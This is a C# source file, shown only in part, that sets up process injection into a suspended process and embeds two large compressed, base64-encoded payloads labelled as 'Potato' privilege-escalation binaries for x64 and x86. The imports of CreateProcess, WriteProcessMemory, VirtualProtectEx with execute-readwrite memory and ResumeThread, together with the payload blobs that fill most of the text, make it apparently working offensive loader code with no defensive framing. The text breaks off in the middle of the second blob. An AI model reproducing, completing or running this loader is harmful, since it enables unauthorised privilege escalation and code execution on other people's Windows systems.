using System;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Drawing2D;
using System.IO;
using System.Runtime.InteropServices;
using System.IO.Compression;
using System.Text;
using System.Windows.Forms;
using Microsoft.Win32;

namespace VM8CN
{
    static class Program
    {
        const uint CREATE_SUSPENDED = 0x00000004;
        const uint PAGE_EXECUTE_READWRITE = 0x40;

        [StructLayout(LayoutKind.Sequential)]
        struct STARTUPINFO
        {
            public int cb; public IntPtr lpReserved; public IntPtr lpDesktop; public IntPtr lpTitle;
            public int dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
            public short wShowWindow, cbReserved2; public IntPtr lpReserved2;
            public IntPtr hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PROCESS_INFORMATION { public IntPtr hProcess, hThread; public int dwProcessId, dwThreadId; }

        [StructLayout(LayoutKind.Sequential)]
        struct PROCESS_BASIC_INFORMATION
        {
            public IntPtr ExitStatus; public IntPtr PebBaseAddress; public IntPtr AffinityMask;
            public IntPtr BasePriority; public IntPtr UniqueProcessId; public IntPtr InheritedFromUniqueProcessId;
        }

        [DllImport("ntdll.dll")]
        static extern int NtQueryInformationProcess(IntPtr h, int cls, ref PROCESS_BASIC_INFORMATION pbi, int len, out int ret);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool ReadProcessMemory(IntPtr h, IntPtr addr, byte[] buf, IntPtr size, out IntPtr read);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteProcessMemory(IntPtr h, IntPtr addr, byte[] buf, IntPtr size, out IntPtr written);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr VirtualProtectEx(IntPtr h, IntPtr addr, IntPtr size, uint newProtect, out uint oldProtect);
        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
        static extern bool CreateProcess(string app, string cmd, IntPtr pa, IntPtr ta, bool inherit,
            uint flags, IntPtr env, string cwd, ref STARTUPINFO si, out PROCESS_INFORMATION pi);
        [DllImport("kernel32.dll")]
        static extern uint ResumeThread(IntPtr hThread);
        [DllImport("kernel32.dll")]
        static extern bool CloseHandle(IntPtr h);
        [DllImport("kernel32.dll")]
        static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

        internal static readonly string GZ_POTATO_X64 =
            "H4sIAAAAAAAC/6V7f3xbxZXvzW4XRLct7pa4asq2F1gvMiWOrB+xUHk8OyHBgfxQfhBEoeCEOJGBgJuE4LIQ/F5L1/votgb6wAW2"
            + "tROH6IWUyJZky5Zsy/IvWbbla0mWRD75IUISHBJSg0Os2HHem3Pm3qt7Jbn/PCBhzvecOefMmZkzP+4oUbSQ+SbDBHs910NjbfGm"
            + "8aQUcHzVddhqWMj8EwEc0cPsIyWbV7Chy/1O15eBDn86w7R8DQuMBGF8lzBOtlodjg4rMFnQlyT4QopzDv8FWmnDqpUr2a7zynuy"
            + "8O4v2VRCeIZ7UJ9Ml/2K4wvTPSkHSkCN4FllOkPwrOYeuWeEidrqCX6LxDrgK9dtWEOMe7OweL8SEr8ETeBXkuDfouYFj3KMC5lv"
            + "8x4JzqiMcmfWmLSootiYUitgoLbaSNWeZEs2rlrHDsy1HK0lUI4ccnwRnLIR+F8Z5i78h9Rv6nS328/2HnOca3bHPmVVeRVL8iry"
            + "KfsuQ5m0w89FjlUTQMEwTg8YDU4lUuTI5/bBSUJ+j2HCzZ7rUVewPzTWdMBxzj7Y9sFtyi0LmX9kGECDDkALqrbwVf0XUNMWvgGt"
            + "Vk84EgeL1VuxAVCn2R24HD7mGLIPc19ZCfxjORzucR9aHNvf/Ek4MHqm2T0+52+1bFvIfIdhuC+6BqONnkb3pa7DAU/9NjQykvR9"
            + "1n2kIwyQfxu6PD4XOda6f2jEPxptHLgwMFVQUDBJODdTjuMD7xfuuMtBUEX5Qub71M+OD6ONgfOOc/4LYLrpC8ItLkerrdeDX/ZP"
            + "Qw1ompmASoYZuOC52Hy+d8bZGw54rrePjF4Mf+C74P7KWo6D6JGK57Y9/+JuFpyDWkY2r0K5HdVFjo2eApXN7q7BcI9lO/ZJqmU1"
            + "BPgGw0CxbjuNYsjZO5J0fj4+5D5koxBwQ6dHToNqbjuGHtoKJLuDdrJjPOTsgCbV7sAqUISxCDIKC3pCGwpjPXDIdtxiQc/9n3ET"
            + "gWjLUTBBvTpwpJaw7oA2Owd8HsEVZ+/t4BmVuT1k7zlHQuYlkj9iGPeX/gaIDRiNRVtnHR817x+3D191doz6WjsUFeii0++YI2Fh"
            + "ey4oK7AJg5H2KfBJTcgbGCYQCfdEuVJC3ER9hfFgLCP0jQwzfHm8w3fBWEkpGn1jNa0YGgPnayswNbgc0X4qrPJcHr5qO5tvq8DW"
            + "w1j19A996p6BwccJoP1KCpys4Pu6+Ty0mjY1ZHf2shtWPLBireFpbMdoJNBJHTA9jaEOXW+Og6/OeLTVQiG+KjrmfxpnD7SIXcIC"
            + "kngGXYWifX8g4ggG5kJj9iOjJ03PYmCAAV3E7BRJmIemneKkg/ma8xyStnNNnWS47WafQ6Vt8fAxYgascX2j+0kfmX+BI4w733va"
            + "Sov+htFZGy2GPwj3uH6BigJnyMBo8pyZ/AU2oXlw7KovAAO59CXFLoRAInTZGwWpW3dh/aGPW/yqXVh/+Jzb3Xsg0GHYhWGigvbG"
            + "hgMmee2gO9pTSWv39bb3VVNxtB7ud0Yb6qi6nq6eC9GGwJyNrz3V9HlXPNoPFvxUYsjOfRXqbzmaoBpsDtA8ONFinaRA7KC/oXk/"
            + "SDC7scLIkP1K85DzYM5uVNn5Yc9x/1xL0H3ENaSiEs7p8dnAXNRp2I3Zq9Ux+hUYBh1g2Lxb9AWg1g6yIlEoHPJc4+Zih0Gqhuoa"
            + "HB31AVlPyY6BFj+QNloBRpGrwxOGTvKnIG6u72DL0dh0YjeOz/7L4R6QAJ+6vkpSTUA0JTx/UezB4e9sGrAZWSUh/oG0+ZKDJJ89"
            + "OEt6j5Ak4TTeS8Vil7gGI1u6B/VC9ceW79n1rPOge/rn5j3YWud0xzH2sY2lq1Zu+sny1Q/9vHKP2FoY70Mf+wI1e3B2joXtH7Nq"
            + "dufuuj04tpEuVANilSAaRFwSRIuIX4LoEIlLED0iE3twOEeOQfO7vopyEB1oueIFcRZGjsWmBkdZKRAODY4a5MCozySvMuqzUCDS"
            + "2GINnQWlNRTAjh1rbnF/WfcCzaJNHeEWa9ANjG1VGEduoP+Yf7wyRXRffTlFBM/WpIih3jpJnTlrimi5bksRIfcEJQIftVyP+JIC"
            + "EXJHfIpf4kQJfBTx5dBiZ1/Edyst2oYivn+hxf5TEd/dtNh9NeIz0OJQb8RXTIv+uYivlBbBiJkWwYT1ZYw05PDBq04vDjeSfIws"
            + "9zImd7q0AIvklcGJJlfXYO/xoAPWYFhSX8FlBGrDVmQgmaqvfgW3RlAl6IANJxEvfQW3QICFxmKeJlfnCDdNcMsrmHpBDYxnmnxS"
            + "qupewU1kszt6yB519qZyE1v6kovygg7oTGcv9cIxxTUQtfFX5mkbsw+HPHhAK1CY3YfbBnBvkAs6gA0bg33YRtyJUc8jx5oPtvYR"
            + "Vt0+HCcU7b/ccrThgG0fjmXabICM/n2SNRq2cgmq0P51wOM+mtrhYc5/Fbc08kCgcyrC+YGQl9l7Yb6pjcSf4GEaB9Or1MpJ2Ge4"
            + "485py6sS3yD+JBX/CpsNOZ1UCrrJXxCXyl9hYoE2sZtLVlWnSKhcT0mfJ9pPuOtsKRK4HCEXk2F51HXOyIr7ICvXN9YweinoAP/u"
            + "JP3m4Dh/sD3Y/HFs+s7b2F9jggqcsV8pyatgXsMOBA/B+joW8nzPOdtZEl/2NUw4Q18Tz0iD89Sv0dQP9D3qvGIJWaTPM0nIpeq8"
            + "MgmpV+dVvoahFXwcvBq6PDgR7SFWagnnn1McWBRDl7u7wheggf0ftoOM9zUMvyDjm+oaav0sdH2og9cx8RruLaXahQASbs5vMrg+"
            + "D9hHbs3rOExbo31nmq1cMDUirYSRSxnsQxtZOZNL1YLTSIqR8ztkCMagVtg+eKZ/2vIGBiTUb58ba4h8Wf0GDhAIvBDyujfoEQX6"
            + "Quqs7Q0c1LCCkiwAG4iqN3HBKVSzQXcNX9aQcp0Er5fg1jexJ5fqSNnV4PzURWmthqf9VBZpjpY1IBvndSwl5cSbmLUMpFj8Flbf"
            + "vKxkLQvba+4tbIv7aswD25O7yY6o8m26ppN9Z6ClaZJ7G5vmdcQikDkKhP+Sb+OSiNu6WZIfSG1Ht/Id7K/AONnCIghsMLZ4eWnJ"
            + "JsM7qDkWbe8jabLBJCWjnEVKOqaq36G7ESSH446pOgrAieXO4U+4sTutEqDzaJP1zsQf0dVxN+1T4XxXoHgXR3D3x4GmNI7lXWwE"
            + "PXvA+attzjFVIwWFfX+9FHT09Q2Hxnwz5vfQZTjbRRoHJyyUdDW7BoCs5rlk09Aza++vTZFNrtj+el6YbLxB2EZJ2P4D6X0PB04k"
            + "7r8AJBns3Hu4LADV/YXjXBCWhQlaabDTPgd48j3s3BXrWXp1YXqfnnk+bO4CM/XvU51XQufIYIRNw+QB7H2wwpJaMCUVjQhBkwSI"
            + "bcTwtbYEDxnZxYUGNtrN/oT8b9syg4yjXZrimGQcvQ45ZGBuW2aRcYo0yNGqCee3jbiCB0/az4+0ehuxLSRFtwTH2oa+rv2Az33E"
            + "1Tv09VJKZ5NSWq+U0nBSqnDyA9Ta29X0eW+Xz2NUHELugC3W3jNrVB5C1yKNPpwMrCp2yd6YV7E731h8COvBCPEmuBGjidbjF9Qy"
            + "SgXdg5da/MbKQzjziOdkhlNOk384TuTqCfUvZCORaLsIWZ69jx2csQ/CMuS64jyIWwVyIAEjxvghsf89DkiIRoUVXRg5EG2DNcSo"
            + "pDScFaIftU8ZTVbBbM+FWivODEiV7hkw1WjFDDDqHLH30mI0Hu2pPoLr6XI9O3qy9Wr/NKtqSdBo51uP0LNWOBJnRT4MBj9l4PiQ"
            + "MVR/QZv8npbtiRkkgAaAUgmgB8AsAYr0BLD8Rb4vJnVs2CUPvrB7z+byXVvZVatWsSr3xdGL+WU2esYnHgINLlTZxLErQLU2eiF0"
            + "2DHUcayvF6DQ5dZZq41eiB0euhrmpIxaB+5k1rzw7J6KTVsqWRX4km91pKIhsqCK15GKhoyhcmLHr1p7B5kunEFChUOlEio2VSNS"
            + "RUSyTkKFQ1YJFZuaECky0bikhAqHFC0pKjalFCk94akkVGzKIFI68EVCxabMIqUlPIuEik1ViZSG8GokVGyqTqQKwWsJFZtytWCf"
            + "wjman6D+dEQTT0cK2TZMXawKF758dRuO1JZLI6fpXqftg97j9Lagvo2uAg5vQ9TJdh02umRAW9zItdEFnwCwKBEZVlW6wpxvnExj"
            + "tMV5Rk47jpo1q+5fxQIXphBJt6Z2nHKjvpA7ZGfvu6+M0vfeyw6OAlRFaawGO4f6dlwzkIZ2wbbF6GqnWc4BWwm/RAJqwDphTLTj"
            + "xo6vZr8C1VgV+JFvVLjRZeTBOVhUq3KjJlzYRYPFbnTIeQwvOEN2kxvjvJgNnqRCi2s8GGfIBmB/woNxhm0N5jl29BQXUdkPtJ3L"
            + "V3SksZoSvgv90/0fhvpVHXjiSWe1zrb3Bd2qNVueeqaiPN/UgeuX2FSYJeZueov3oW/O0k3XqmDoNFwI2br5OypYx1xULDTWddjb"
            + "jS16+H4T2zLUdczIUVZ0uns60Y0R8FxsPu3soEm1ezqZDczx8ZXcM0qfuDx0TxvVlOqexn4o9qHHXkfEwa4yseCWcZMPsyyciIyP"
            + "0zL6YfFJF4QqH83VSd9n0UB3l7GGSsKyY6zziZt4YtFGbQBHtOH10Zskcp6GA3Tb6abP47QS8R9WiUkf7nPg3pocYO5meThf0YN7"
            + "7UBbuMfZu8qEyqRbNlUPdqGcT49XpT00TgNk6ZvrPGG7Fmjivqrqofc/ZMkBBtOHreL3t+6Z0j6caN3TTZ8HWuxnR9y1/SgAg4mF"
            + "gVjqRwGIM1ldydpm9tP9CgxYQlr89BKInBvgkhugKj/m3/BfxyJkj9I24wkBmvBjg2Gnh4oXmyqe20EmZJIqqKjcqxMaohgU77aH"
            + "xoamhaASYRXlROOBSMfp4BUJxzWI6jcvW1zywraK5/E6uu8MGZ4BPF3DqtliDTT1T3d+SNZ3Nk9doN3O7txdHcDZBIeIEavT6/zU"
            + "WBvA3oRvATSP5VUYrVKMHAPIyc3oDWCgIN+xq5asM3JUBumSh82ITQTEnIgpT2tMBrC1OMX5AZszxA9YNFU2hGkLHGLXr9vIjtg9"
            + "/aR5VUMY9WUPbyTDJK+ilpB5ZJEl6ad91D4Il2swHkb6Y+EBG+hVgaQBR1Riftn2qTRZ9TDdYyRaIsW02JlsiWyiRViPy4b5XBM6"
            + "DMfe6hFsziP3r2FjVk8IcqwiSI8AjuEjRpKNlVKy63AdIW8l7X++4qnyneXle8p3seItLr9OeIPYk6vWwu7rr94vhF5QjWKc2Og0"
            + "jD1VXIwTkHBdAVv80jg1Zw05gWWO42yBHUK6ZNkxunEhO6X+6dHPB85XUaCnb/QkBdgTdOjHe671zMLeXH1C3JvABQXcnpWeEHMv"
            + "SJhP4NCHTUbTGec0v+2vPIEtEhBx619zAhNkhzNCMm0d1QQnzqHjXNB6AmOOZ5AZVArHMMn1QN0MvaaL91+GpoXmBs7ZZjAmIMhK"
            + "Iuwn8A8zYVYFt6RwcZw/SSvCbb5UQjGLMKRvKVxM4EUkxpGWo1LrrKqkEO+I8i2zaDBTAPoBJWpn8YzpPGq/4uhzJFlVYKS1D+Rg"
            + "45zvmsVpA1Hkbxi4WQwBXCmRXT2PGyepHPQHL6e4hssudAeeelTROOejd0356msYYMgEI1zfcPE1jF/XYfcMOBoZ4jjzNUygANFT"
            + "L2S0ymv8VVLwcMATHe8a9MzWUGgo2WId8XDBjs96zlmvYYOog6CLJUvmrueXvbBnz/PP7eauYRKScDfu2VW+ZSfphM0V5S8mr2FA"
            + "kWGoMrBwuuuMj0+xJQWmghLSLOUcXtKgQKGenKZGPIHOzqvtp8l+X5ApnkMb1DZZoBdjjokddrv74ZaxbA4nHrD7zwzNygZCW2Pn"
            + "KSJSTTW0hTrCcAXkuYY9CgnP+Vl/R741C1uTYnOZ7DsKMcchOzmHH9aAzcLt+09WFqrvXllYSP5o5HZU1/+mpMSk+W9KSq3XXMfd"
            + "DUqu1N+9cundKw2sCs5kS2BlXAKnrHzXdRzuXRc7ToD3IJwPY+86rjmjJ8khv8U+jEdvOOpu3z15HbNL5FjT58OnvS4YMba/RmeG"
            + "Pwl05vxf3OPRHsfbdzKR7Q2dNgOTK72Jo1kJx66ZcHLEr1h0YwzJg8BEE+6Yvf9nvE1k1BJGLv3IClbhA5sn8DXcEhOmjbBuxj3T"
            + "ebhetTXHbDAIFuTCQJMah20c2ZiSkzxJwfnVROC7NKvCjAX3oxypWE/wW/CzqN8xJ+U2HFD/HVaBsMCSgruY4a/vKDRnxzXV2XGt"
            + "NTuu47Lj+iTFYW3loaU4cVR/n44XIW7OwOlEq/l7DPvqJRsGr45+Kbpvywpr4llhLfONbLBOlRXWm+QwuATuV2eFi2xZYUOCwHyq"
            + "Y9OdV/zDvDyNen6e1jw/T1c9P09vzcITWsXNzytKzs8zKG/IhWTMdjaHLosNUxOQbLKkmKY0E9OWZWK6qkxMXyfBBIe9mVjRRCZm"
            + "UNyIWIs3lhD9YzMxjSET05oyMZ0lE9PXSDDBP1smVhTPxAyMArE1BcsLxLoqBaaFh1ibg6Q4obY5U9JQRTHYHomtq8vENK5MTBvP"
            + "xHTJTEyvvAkx2HGlejgT05RmYtqyTExXlYnp6ygGeyzRhjcT00xkYtqcb2ZgOkMmpi/7JqYWwPoiI1bRTk12XGPLjmvj2XEd849Z"
            + "cb0qhY8dGrWJdk3ZcU1Vdlxbnx3X+bPj+kmKw36263BbXLSr/FZWXFOcHddasuO62uy43pXCXYOBw6LdRHZco/h2Vlyrzo7rzNlx"
            + "ffW3cdYAHnWKVq3ZUA2XDdUms6E69jtZUH3pd9AL50hb8/iXrWdFe5XZcU1ddlzrzY7rJrLj+pybEY9yaXYN2XFNWXZcW5Md19my"
            + "4/o4xV2n0uwyOVlxjSo7rjVlx3VV2XF9PcUpGjsv2vVnxzWT2XGt8rtZcV1xdlxv+S5mELh1T2WKTExjzcS0/kxMN5GJ6RX/lMKE"
            + "3K/OxIrMmZihkmA3MUxJISgj5+5antbwtI2ntTzN8bSOpyd5Ws/TOd9DepmgT83Tgj4TTwv6qr+HC/+K9azrVGrRE8EoJ4JxEXSO"
            + "iKDilszqRYZbMqsXld2SWb2oNkt1gzdLdcNEluoG5UIMKFyVpCZQJqYxZ2LaqkxMV5eJ6V0Uwy8sgo14JqZJZmJaZW4GpjNkYnpz"
            + "Lp46Rk43d3GH2mYLRUPV8zA01nkYWm4ehi45D0PPfl/G0IjGS+dhaCrnYWjr5mHovPMw9Inv43YbrstYuBgjR1P3xdBlRpkGaxBm"
            + "02EtwsXpsA7hsnRYj3BNGryMmrSlw9RkPB2mJpkf5MJlCO8ynlIliAaRYgmiRaRMgugQqZYgekTqU8gyqtkrQajmhAShmplFiOCW"
            + "mXcqHdEUpyPasnREV52O6OvTkGWF3nREk0hHtMwP8bgs7tSdvaTiEuL+AOd2q3+IU4D3MzoNdytmCabhsWoJpuUxqwTT8RgnwfQ8"
            + "lkxhywQb7K0pTLBRKsEEG5W3YnMwTy97YTdxsjYd0djSES2Xjugm0xF9zj/zSLQ/dnz0FHFNnY5oTOmItpIg/DMpuL+roSR80wbS"
            + "Skm4WQHSS0koOtscyTghv4HXLMlJyonGmw8CN+dHufgohxRBM57mf4QnRPi8QJYGFm6WMNfChXCZnCcezoBX/yNMziOe5k+hfwNN"
            + "Q/s53+SPcc7zL0XgJwpfdR2GG0cFi9cbgQPhBHwa0FQYxb9YFvdoaSwDQX9EP87j/QibrWoZEfrB3xCqZnHhE/m1LAYmcmLkgI0U"
            + "/47s0Q56hYKfFG5gmO79w2cHr3JUcuhr98XjtDg46r44QWVjU0laCIeY27AQ5RS3oVT7VGxKKRTDIRUpfpO/LcVpYUgB9Hax9LZc"
            + "4XobDufm23LpnXO0pznY3YUjMwVFB3qPg1RNSgu9Xa9PAfR23XYbDnEA4HCxBHbA/pQiSMjwnShO68G7F+rOBHUHADCUpFWAFNzJ"
            + "uV2EBHfY20Ut1B317aIWcKf4dnQGSNEZc0qN4IyF1oKHOHDhXEW1QpH6VkP5eBlNrNZRDUAKvtlSkOCbN6WF+saltIBvCeobkKJv"
            + "yZQawTfFHbnwaQQuxuGzwnIU0OkKCp8pfYl9mc2rqKOQwVCgESDrclRdWLS0QCdgruXoTl6FAChX4mBxnSJTixadI2QFegCrit/a"
            + "4MXl5APiqiR8z4Z5qCjFTTAuViVkkgrfwr2rcuHppH2Ofk8j+fCjkdPO3oyr6dSHuYYDk6swDcG3J/59P/cgRgvajb/FeTBX+FmT"
            + "I+wYgpktfCtQPITXroJ5EGlrjMHFuOqhXPGLHHzSAmh1LsOSufbFwIXmYKQX3s1HOWcv3LKGL8AFa7ejI9xwoGw1+gN3q3zF5Gp+"
            + "oAsfHWrWYFSkLYJLYOVaTER56gL1drbnQvsUXKXClap6LaqEL58AwYe/tbn0qQH8rMFiwvYCC9pbZcLgAsdh6zrmTcB3LbitNWHO"
            + "gh9bAc6j1T9VQrrRqHUGduxqU6fiXqQL9dqlSNfytFqjQ1r535RgzHAPZddTsmgpra26j5JqKmyj5FKdGknDf0dSX0TrenmyUINk"
            + "abESOkNnUKOmQvXO3cU6Axlz+RzhLIShWyjh0HGcX12S5v+yNP+Xpfm/XOZw/XKZw6r7ZQ7b7pc5bFghc9i7Yj6HS1eioI73iVs5"
            + "v//mB6hoITWRoKTWQP2xlFJSTy1O8qSGule1CkmNgZphHqSknqqq4Um+4TkPIVl4D1VVx5NLqSp2NSU1VJVttTyqhjXyqHrXyKNa"
            + "ulYWVW6tLKrmdbKoJtbJomoxyaI6aZovqlXrZVFlNswf1ZoNsqjmbJRFtW6jLKrsJllUrZtkUVU/LIuq62FZVIs3y6Lq3yyLqukR"
            + "WVQnH5FHrcosixrzqCxqNY/KopbzM1nU6n4mixr72HxRsz4mi5r68fmj5npcFrXin8ui5v+5LGqmJ2RRiz8hi1rZk7KoTTwpi1pl"
            + "mSxqyTJZ1Kq3yKKm2KqEZYxPOLWUWkoVqZ+SR9T1lCyixdtkEfVvk0XUVC6LaLxcFtGy7fNFdGK7LKKVO+aPaHKHLKLVFllEFRWy"
            + "iNZWyCKqfFoW0fqnZRFVPSOLqO0ZWUQNz8oi6n1WFtHSndKIcjulEU08p4RFCF4SwUMA+CkGffpkeV4Je2dgBGJjDRT07lFKHgSW"
            + "vqCUPBbkRAoeEpr3KiWPDBMiBQ8QLS8qJY8TJ0UKHi5WVSkljxqZXyolDx5rJFQ4lPOSUvJQsk5ChUPsvyklDyxN+5SSx5dxCRUO"
            + "lb2qlDzarP2fSsmDTuWvlJLHnvUSKspxv1GmnuI4vbbXkewfH7HiTwB/q8RfpuFTYC8hcD/gclCg9D9FgN/J/yeKw06eLTH/LkUs"
            + "Y95Qwn6r4wppvVAkTX+TL0a5ujdRuuMKu3rlCvYtnoAtvjVFhEPqP6RNnD/IE37x/0Zaqy7iExuldWp+0JjeRppMFn76U3ppoY7q"
            + "K3sHR0tR4VIDjtaRfs+VfKYOQTL8EdNWkQGZX0PBIl5QW0VGeH7OH+Xu1RH6Zrr+8FLEcj77rtxpK6FzqNOCAaIgX/2e3HfXe3Lf"
            + "i9/HauC74ALRmO9/X94EmA75pv/CugZhosX/C7sO7FBlZX9Swu6rUEPmLa8NDOdP/IkK6rT8Elr5ZwosFbJBTr1SOErASw31fiSh"
            + "CPtTjpBkd9123PsFPB3sudZ9qaDyAIrAUTcQHvEkKQnvCvqn2cLqRimpURyUktpaGamraVMKP3mFA/b9bqWwpYT38nFKwnMcIJkO"
            + "Xth+BYT/QEl4L9PcZj/o6aTkJcdUbKL3E1MXko7kiLU50e040yXTXOVV0pONHX9E+61umSFXtzL1FGpPD18zjEdBRS/y4JNMk1/d"
            + "hzx6q+4c6ZWSUc7cLyFdpy5Kydj5ysvYEdC9fFK7qhR/YFM6oxR/eMPN4ICgl4IqOlPzzbMI6ig41Esf1xGQbNiXUlBfUJhvuYaI"
            + "gSJFBCnzLMIfvje099nOwk2utROBKCcAk95F4Ke9kZKGHiRbx4OHWrs8Z6r7kCRHED+Q/oFFEA7HFBA5gUWQDxxTw9fMwzzu/XK4"
            + "pz6IeItjzDrBLYLs5R8avLq4ZVgdTlFRrmo8RdkbvTHUwDV0DA/3KI4hEeWAMB3ndQNRdxL9GT4bnrM3sIWJhJTUqD6VktrKs4tg"
            + "GnV+6o02dxH7rs+QTekox3wuZdsbSy8i2/9J+wj8Arn2kkhCE+OTIgmOsFNIcg1tx1s/G/jY8jUfJ0rappF0TFGy5voi6JcHtjy7"
            + "ZccWFsKsXPBDSSjUf1zIrGQWPPzk1Dssk8eoGR1TQY6oUNLISizzu7WsSF0pF0o3bBBKoV/WUmV5zG7m/19Z/F14ZrQgVWUx+fPS"
            + "S7+u63xd+R48M0pjGR95fvvqP8NbpgWW9RO1LKNi7mIKyJ98pvrP8NJswYl15sc2PrlmA8usYNaTGp2vP/dqAQP/ltbDr+4W1G94"
            + "5feZzDIrvI9bcFPt+a2X9t5o+ffyK2vveVR9eCERkqhczugJYHp7xROWzam66iPw/oxXnF2k9iO0LWia3jmyKcVk8NceWF/OqG1G"
            + "xUKtRY92bNU9euWJU79PiRQ74Gka1s3GLnPD4zBJC9Ywq5j7yR+WYbd/43FehwcjR/3PJuDtSdOymVnGlDBridCaNwRTtl6JlmwC"
            + "jw9m77dBbL2g/Gx57EkqbwrCG9UF0O2Jcuj+RBDbmigff3bjVubJt35fvr7z9RsfNeI43M2YRzHGJcxG4v46xoj9e+Ojd+1Yssm6"
            + "oXYUm/C/trKMIMAyoOGGDWve+HjfotqNtUYmQYRUzIJvbSp/Bmq/Rjz96dor5X/+A/hrIAiI/ew3p7a+9fuZ9fmMiUvzZ0bmTx0H"
            + "P6ciJn9a1rWPmgHjhYzchZn1RibO4egb23v3JjAOfWhkcsYQBAmokUcmgZEpHsOgAAhjzMhUjmFUNxMJqpF6XzMGb2wX5K2911JH"
            + "i5Edv91kpSpzH52oLS1/fwc4ZWQ4qnJs4wLSL4XERlIKaCCQIawG8YBqMEmMjImCa8iIWUHMfu/VZtKQyhDOZxUT/1Pj6xCIQpy+"
            + "OtLPthD2c4qlJ0wNYXAheHK64CESE0HNZAg9gNBTQBnGVqbiRuHSMPogwANvFFn+fXdlGMcB9JM00v/28uuPGBk/rfH2H28iXUvl"
            + "jQwTwRqPkIG/hh8WF3eVbbzt6ZufJDYi6MvCJ4PbKFATQRUbSbNXE2noNKI3Ai9wF1ifMj0GUsw4kqGn6ABjCWkg2eUp4K/ZAAaW"
            + "bFK9AGwYWnmY34TBJXX6F+9aN5DQHcc8NPVO/F3IjKwkxZ7baH7MuJZOmMnjYoLLFK2+ijoggf4tHd6rYi4DUanY4rW/3gtVzTNo"
            + "5q4dIDS79uF1kCxZ5jb8t/jHuTAn2ipn18Mw+R//8Zdt95X/eu/UO2/UgVgdmyuE6U/mwF7Dv+YKcx9an8pbFsrAtCZjqJbnUuP7"
            + "tqo3SCMFM28Cr4IxiQvJwbYC7hjJHIVIxlfAHeaCoZc2rps0g0RyBdxhSgAW+0K9Mhe6C5yG7nmR2cLsZe4mRnYylYwWS1sJuh1L"
            + "W0iF7TxXR6h85git3v8ftDpUrhCr6/jS87zKF0l5i1jaS6qr8Lo5I0+WPiA2TohmzoO50tQpWeoehE9EGL4UWEnAW1Pg3ic6Xzeu"
            + "hdyYEvl/joyXDV5MAAA=";
        internal static readonly string GZ_POTATO_X86 =
            "H4sIAAAAAAAC/6V7f1yTV5rva9c7de56d507yuXO9d77zrZsQ4sY8gNixukC/ihMUVHR4pS2aMXCjra0oqWOM4uus6WtneLU7bBb"
            + "76xU2mYt2waSQCABAoRfIQkhCUmkjFKLFit1rFBBBT97nue875v3TcL8c9tqz/N9znnOc55zznOe87wnlcxy5r8yjNtuve8dag7V"
            + "D58RA8Zb7ec1i5Yz/50AxsB59qmMnRtY73SPyfytozUvkpG7bhMLjP2E8QPCuNikMxpbdcBkQd4Jgq+guMfYd5022pa9cSPbfq02"
            + "Fm99Rl4G4dmpPIksw23jN6MiBTJADK/ZbCSD12zZA1LNCBOlyQi+XNQ74Bu3bNtEOs+KweL0Kn4grBcvCfSqIPhS2j2vUTWB/hun"
            + "Ea9MXYQym3KVKMIuEstjIJb5Cyr2IpuxPXsL2zvf+NkyAi2TQsZv3FNyAv8twzyK/5D29W2WFsMV+4jxaoMl+CUrSyhZnVCSSNmP"
            + "av5WPOFX/SPlBFjCMCYrdOqe8odJ19eG/jFC/pBhfA3W+wGzu8c7VH/OeNXQ3/zRj5c8spz5S4YB1G0ENLnwEa5p33WQZHuEG0CT"
            + "zurzh6DHPBkOANo0WBzTvhHjgMHpuXWUwP9XCvu6LB+vCn7Q8IXPMTjeYBme72tiH13O/BXDeL5p7w/UWmstN9rPO6y5j2InrtnO"
            + "rzrqWn0AlT2KKg/P+0eaPhhw9Q0Ganuv904lJyefIZy/phzjR7ZvLCGzkaB6gv4PqmfrJ4FaxzXj1b7r0HX9N4Q7Tnttuu/+tmcG"
            + "WsDQ5ggYzzC9162TDdfsd012n8N6v8U1OOn7qPO65VbOY7iInip5ce9Lrx5kQTlopWUTSoyPoTj/yOAlENlgae/3dS1OwjkJj4wl"
            + "wGKGgWJSErWi12R3zZq+Hh6wfJxOIeB6L7sug+iCJDQ9jBXIOirQbRz2mlphSPGrsAkUYS1CncpVqAkdKKx1x8f60YlVqHnfV54J"
            + "R6DxM+iCanWubmnycuYhGLOpt9PKq2Ky/w1oRuv8jdfQdZWYbC2p+X8YxvJtXw3YBjoNBpruGT9t+GDY4Lxjah3sbGqtSEYVTX3G"
            + "eWIWtut6VTIOod/fMgU66Qj5PYZx+H1dAY+VEN+nusJ60HoI/SDDOKeHWzuva8coRa2vvUkbeodA+blkdA1mY6CHVpZZp5139FcS"
            + "V67G0cNatfYMfGm5C4tPw4OG22EwfzU31w3XYNR0qF6Dyc5u2/DEhs1nVuM4Bv2ONqqAfjWa2nu/IQS6mkKBJjuFuKao2Eo57h4Y"
            + "EbuaRSQFVYWi4QOH3+h2zHuHDHWDF6tS0DDAgCnSKAQS9mGFQth0sF/TlUjqr9a3keV2MEeJQptDvhHSDfTm6R78gMxRbiquMM81"
            + "++WztNhXM3hPR4u+j3xd+lQU5BgnC6PeOj6eikNo6B+60+mAhZx1ZJZCUMM7bQtAraVp2H7gQmPf8jRs77xqsdjPOVofTkMz0YqG"
            + "2ppzmjRJa7cl0JVHW3fbW7r30urYu6/HFKgpp+K62ruuB2oc8ye51lP1X7eHAj3Qw1laY8DgueXtIY6RStAbQXL/RKPOToHgh301"
            + "DR9ADT9t4Bow3G4YMH04RkW2fdI12jff6LbUmQdmaQ3TzPA9x3zAtESD3qvJOHgLOgYZ0LFMI+gCUFOro3UthXxe65xnPngeauVq"
            + "6PIeHOwEci8lW3sb+4Asow1gFZlbrT6YpMow5Jnv/rDxs+DMGQ2uz55pXxfUAJ3abxmpJCDqx6z/Ydfg8jfV9+q1rJ8Q/4WM+YZx"
            + "SjuqwV1iryNOwqSdptWCNzw1WnaOyoXmT68re2W/6UPLzDNL1+BoTTOtI+zT27OyN+Y9ti7nyWfYNcJoYb0PXOh0qNbg7hzyGS6w"
            + "cvbAwfVrcG0jnSIHJE+EKBDZK0KUiJSJEBUiJ0SIGpHTa3A5+0dg+O23Ah6wDoxcv0bYhf6R4FT/oF0M+Lz9g6NSYLBzWtpksHOp"
